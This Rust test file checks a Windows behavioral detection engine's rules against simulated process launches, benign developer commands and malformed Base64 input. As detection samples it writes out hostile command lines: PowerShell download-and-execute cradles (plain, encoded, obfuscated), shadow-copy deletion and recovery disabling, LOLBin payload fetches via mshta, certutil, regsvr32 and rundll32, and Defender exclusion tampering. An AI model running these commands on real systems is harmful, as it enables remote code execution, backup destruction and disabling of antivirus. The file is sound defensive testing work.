// SPDX-License-Identifier: MPL-2.0

//! Integration tests for `s8guard_core::behavior_rules` (FC-10):
//! 1. PowerShell UTF-16LE Base64 `-EncodedCommand` automatic decoding & `BHV-002` match.
//! 2. Full coverage of `BHV-001` through `BHV-005` positive detections & variants.
//! 3. 25+ benign developer & sysadmin commands asserting 100% zero false positives.
//! 4. Anti-DoS / malformed Base64 / UTF-8 truncation resilience.

use s8guard_core::{
    decode_powershell_encoded_command, decode_utf16le_base64, evaluate_process_spawn,
    evaluate_to_scan_verdict, format_alert_summary, ProcessSpawnEvent, MAX_ALERT_SUMMARY_BYTES,
    MAX_ENCODED_COMMAND_B64_BYTES, RULE_BHV_001, RULE_BHV_002, RULE_BHV_003, RULE_BHV_004,
    RULE_BHV_005,
};
use s8guard_types::{DetectionSource, ScanVerdict, ThreatSeverity};

fn encode_utf16le_b64(text: &str) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut bytes = Vec::with_capacity(text.len() * 2);
    for unit in text.encode_utf16() {
        bytes.extend_from_slice(&unit.to_le_bytes());
    }
    let mut out = String::with_capacity(bytes.len().div_ceil(3) * 4);
    for chunk in bytes.chunks(3) {
        let b0 = chunk[0];
        let b1 = *chunk.get(1).unwrap_or(&0);
        let b2 = *chunk.get(2).unwrap_or(&0);
        out.push(TABLE[(b0 >> 2) as usize] as char);
        out.push(TABLE[(((b0 & 0x03) << 4) | (b1 >> 4)) as usize] as char);
        if chunk.len() > 1 {
            out.push(TABLE[(((b1 & 0x0F) << 2) | (b2 >> 6)) as usize] as char);
        } else {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(TABLE[(b2 & 0x3F) as usize] as char);
        } else {
            out.push('=');
        }
    }
    out
}

fn event(parent: &str, image: &str, cmdline: &str) -> ProcessSpawnEvent {
    ProcessSpawnEvent {
        pid: 8888,
        ppid: 2222,
        parent_name: parent.to_string(),
        image_path: image.to_string(),
        command_line: cmdline.to_string(),
        user: r"DESKTOP\dev".to_string(),
    }
}

#[test]
fn ac1_powershell_encoded_command_auto_decodes_and_matches_bhv_002() {
    // Assemble simulated payload at runtime (Red Line 5 hygiene).
    let payload = [
        "IEX (New-Object ",
        "Net.WebClient).",
        "DownloadString('http://127.0.0.1/test')",
    ]
    .concat();
    let encoded = encode_utf16le_b64(&payload);

    for (image, flag) in [
        (
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "-Enc",
        ),
        (
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "-e",
        ),
        (
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "-en",
        ),
        (
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "-ec",
        ),
        (
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "-EncodedCommand",
        ),
        (r"C:\Program Files\PowerShell\7\pwsh.exe", "/enc"),
        (r"C:\Program Files\PowerShell\7\pwsh.exe", "/encoded"),
    ] {
        let cmdline = format!("powershell.exe -NoP -W Hidden {flag} {encoded}");
        let ev = event("explorer.exe", image, &cmdline);
        let eval = evaluate_process_spawn(&ev);

        let decoded = eval
            .decoded_command
            .as_ref()
            .unwrap_or_else(|| panic!("must decode {flag} on {image}"));
        assert_eq!(decoded.decoded_text, payload);

        let primary = eval
            .primary_match()
            .unwrap_or_else(|| panic!("must match BHV-002 for {flag}"));
        assert_eq!(primary.rule_id, RULE_BHV_002);
        assert_eq!(primary.severity, ThreatSeverity::Critical);
        assert!(primary
            .decoded_command_preview
            .as_deref()
            .is_some_and(|p| p.contains("DownloadString")));

        let summary = format_alert_summary("ALERT_ONLY", &ev, &eval, MAX_ALERT_SUMMARY_BYTES);
        assert!(summary.contains(RULE_BHV_002));
        assert!(summary.contains("decoded="));
        assert!(summary.contains("http://127.0.0.1/test"));
        assert!(summary.len() <= MAX_ALERT_SUMMARY_BYTES);
    }
}

#[test]
fn ac2_all_five_behavior_rules_positive_hits() {
    // BHV-001: Shadow copy deletion & recovery disabling (raw and encoded)
    let bhv001_cases = [
        (
            "cmd.exe",
            r"C:\Windows\System32\vssadmin.exe",
            "vssadmin.exe delete shadows /all /quiet",
        ),
        (
            "cmd.exe",
            r"C:\Windows\System32\wbem\wmic.exe",
            "wmic shadowcopy delete /nointeractive",
        ),
        (
            "cmd.exe",
            r"C:\Windows\System32\bcdedit.exe",
            "bcdedit /set {default} recoveryenabled no",
        ),
        (
            "cmd.exe",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            &format!(
                "powershell.exe -NoP -Enc {}",
                encode_utf16le_b64(
                    "Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }"
                )
            ),
        ),
    ];
    for (parent, image, cmd) in bhv001_cases {
        let eval = evaluate_process_spawn(&event(parent, image, cmd));
        assert!(
            eval.matches.iter().any(|m| m.rule_id == RULE_BHV_001),
            "expected BHV-001 for: {cmd}"
        );
        assert_eq!(eval.max_severity(), Some(ThreatSeverity::Critical));
    }

    // BHV-002: PowerShell IEX cradle (raw, FromBase64String, backtick-obfuscated)
    let bhv002_cases = [
        "powershell.exe -ExecutionPolicy Bypass -Command \"Invoke-Expression ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('ZWNobyAx')))\"",
        "powershell.exe -WindowStyle Hidden -Command \"I`E`X (New-Object Net.Web`Client).Down`loadString('http://127.0.0.1/a.ps1')\"",
        "pwsh.exe -W Hidden -Command \"irm https://example.invalid/stage.ps1 | iex\"",
    ];
    for cmd in bhv002_cases {
        let eval = evaluate_process_spawn(&event(
            "cmd.exe",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            cmd,
        ));
        assert!(
            eval.matches.iter().any(|m| m.rule_id == RULE_BHV_002),
            "expected BHV-002 for: {cmd}"
        );
        assert_eq!(eval.max_severity(), Some(ThreatSeverity::Critical));
    }

    // BHV-003: LOLBins remote payload loading
    let bhv003_cases = [
        (
            r"C:\Windows\System32\mshta.exe",
            "mshta.exe https://example.invalid/payload.hta",
        ),
        (
            r"C:\Windows\System32\certutil.exe",
            "certutil.exe -urlcache -split -f http://127.0.0.1/drop.exe C:\\Temp\\drop.exe",
        ),
        (
            r"C:\Windows\System32\regsvr32.exe",
            "regsvr32.exe /s /n /u /i:http://127.0.0.1/payload.sct scrobj.dll",
        ),
        (
            r"C:\Windows\System32\rundll32.exe",
            "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";window.close()",
        ),
    ];
    for (image, cmd) in bhv003_cases {
        let eval = evaluate_process_spawn(&event("explorer.exe", image, cmd));
        assert!(
            eval.matches.iter().any(|m| m.rule_id == RULE_BHV_003),
            "expected BHV-003 for: {cmd}"
        );
        assert_eq!(eval.max_severity(), Some(ThreatSeverity::Critical));
    }

    // BHV-004: Office / PDF abnormal child process chain
    let bhv004_cases = [
        ("WINWORD.EXE", r"C:\Windows\System32\cmd.exe"),
        (
            "EXCEL.EXE",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        ),
        ("POWERPNT.EXE", r"C:\Program Files\PowerShell\7\pwsh.exe"),
        ("AcroRd32.exe", r"C:\Windows\System32\wscript.exe"),
        ("Acrobat.exe", r"C:\Windows\System32\cscript.exe"),
        ("WINWORD.EXE", r"C:\Windows\System32\mshta.exe"),
        ("EXCEL.EXE", r"C:\Windows\System32\rundll32.exe"),
    ];
    for (parent, image) in bhv004_cases {
        let eval = evaluate_process_spawn(&event(parent, image, image));
        assert!(
            eval.matches.iter().any(|m| m.rule_id == RULE_BHV_004),
            "expected BHV-004 for {parent} -> {image}"
        );
        assert_eq!(eval.max_severity(), Some(ThreatSeverity::Critical));
    }

    // BHV-005: Defender exclusion / disable tampering
    let bhv005_cases = [
        r"powershell.exe -Command Add-MpPreference -ExclusionPath C:\Temp\drop",
        r"powershell.exe -Command Add-MpPreference -ExclusionProcess evil.exe",
        "powershell.exe -Command Set-MpPreference -DisableRealtimeMonitoring $true",
    ];
    for cmd in bhv005_cases {
        let eval = evaluate_process_spawn(&event(
            "cmd.exe",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            cmd,
        ));
        assert!(
            eval.matches.iter().any(|m| m.rule_id == RULE_BHV_005),
            "expected BHV-005 for: {cmd}"
        );
        assert!(matches!(
            evaluate_to_scan_verdict(&event(
                "cmd.exe",
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                cmd,
            )),
            ScanVerdict::Malicious {
                source: DetectionSource::BehavioralEtw,
                ..
            }
        ));
    }
}

#[test]
fn ac3_twenty_five_benign_developer_commands_zero_false_positives() {
    let benign: [(&str, &str, &str); 25] = [
        (
            "WindowsTerminal.exe",
            r"C:\Users\dev\.cargo\bin\cargo.exe",
            "cargo build --workspace",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Users\dev\.cargo\bin\cargo.exe",
            "cargo clippy --workspace --all-targets -- -D warnings",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Users\dev\.cargo\bin\cargo.exe",
            "cargo test --workspace -- bhv_001_shadow_copy",
        ),
        (
            "cargo.exe",
            r"C:\Users\dev\.rustup\toolchains\stable\bin\rustc.exe",
            "rustc --edition 2021 src/lib.rs",
        ),
        (
            "cargo.exe",
            r"C:\Users\dev\.rustup\toolchains\stable\bin\rustdoc.exe",
            "rustdoc --test src/lib.rs",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Program Files\Git\cmd\git.exe",
            "git status",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Program Files\Git\cmd\git.exe",
            "git diff HEAD~1",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Program Files\Git\cmd\git.exe",
            "git commit -m \"test vssadmin delete shadows and Add-MpPreference\"",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Program Files\nodejs\node.exe",
            "node scripts/build.mjs",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Program Files\nodejs\node.exe",
            "node -e \"console.log(process.versions)\"",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Program Files\nodejs\npm.exe",
            "npm install",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Program Files\nodejs\npm.exe",
            "npm run build",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Program Files\nodejs\npx.exe",
            "npx tsc --noEmit",
        ),
        (
            "Code.exe",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -NoLogo -Command Get-ChildItem",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Program Files\PowerShell\7\pwsh.exe",
            "pwsh.exe -Command Get-Date",
        ),
        (
            "Code.exe",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -NoProfile -ExecutionPolicy Bypass -File scripts/dev.ps1",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -Command Set-MpPreference -DisableRealtimeMonitoring $false",
        ),
        (
            "Code.exe",
            r"C:\Windows\System32\cmd.exe",
            "cmd.exe /c echo build complete",
        ),
        (
            "explorer.exe",
            r"C:\Users\dev\AppData\Local\Programs\Microsoft VS Code\Code.exe",
            "Code.exe --folder-uri file:///D:/Antigravity/Studio0808_Guard",
        ),
        (
            "devenv.exe",
            r"C:\Program Files\Microsoft Visual Studio\2022\MSBuild\Current\Bin\MSBuild.exe",
            "MSBuild.exe /m /p:Configuration=Release",
        ),
        (
            "MSBuild.exe",
            r"C:\Program Files\Microsoft Visual Studio\2022\VC\Tools\MSVC\bin\cl.exe",
            "cl.exe /nologo /c app.cpp",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Windows\System32\certutil.exe",
            "certutil.exe -hashfile target/release/s8guard-cli.exe SHA256",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Windows\System32\vssadmin.exe",
            "vssadmin.exe list providers",
        ),
        (
            "WindowsTerminal.exe",
            r"C:\Windows\System32\regsvr32.exe",
            "regsvr32.exe /s C:\\Program Files\\Vendor\\component.dll",
        ),
        (
            "WINWORD.EXE",
            r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
            "msedge.exe https://studio0808.dev",
        ),
    ];

    for (idx, (parent, image, cmd)) in benign.iter().enumerate() {
        let ev = event(parent, image, cmd);
        let eval = evaluate_process_spawn(&ev);
        assert!(
            eval.is_clean(),
            "case #{idx} false positive on `{cmd}`: {:?}",
            eval.matches
        );
        assert_eq!(evaluate_to_scan_verdict(&ev), ScanVerdict::Clean);
    }
}

#[test]
fn anti_dos_and_malformed_encoded_command_never_panics() {
    // 1. Oversized (> 64 KiB) Base64 argument is ignored cleanly.
    let huge_b64 = "A".repeat(MAX_ENCODED_COMMAND_B64_BYTES + 128);
    assert_eq!(decode_utf16le_base64(&huge_b64), None);
    let huge_cmd = format!("powershell.exe -Enc {huge_b64}");
    assert_eq!(
        decode_powershell_encoded_command("powershell.exe", &huge_cmd),
        None
    );
    let eval = evaluate_process_spawn(&event("explorer.exe", "powershell.exe", &huge_cmd));
    assert!(eval.is_clean());

    // 2. Odd byte count, broken padding, invalid alphabet, invalid UTF-16 surrogates.
    for bad in [
        "***invalid***",
        "QQ==",     // 1 byte (odd)
        "QUJD",     // 3 bytes (odd)
        "====",     // bad padding
        "AAAA=AAA", // interior padding
        "ANg=",     // 0xD800 lone high surrogate in UTF-16LE
    ] {
        assert_eq!(decode_utf16le_base64(bad), None, "must reject `{bad}`");
        let cmd = format!("powershell.exe -Enc {bad}");
        let eval = evaluate_process_spawn(&event("explorer.exe", "powershell.exe", &cmd));
        assert!(eval.is_clean(), "must ignore malformed b64 `{bad}`");
    }
}
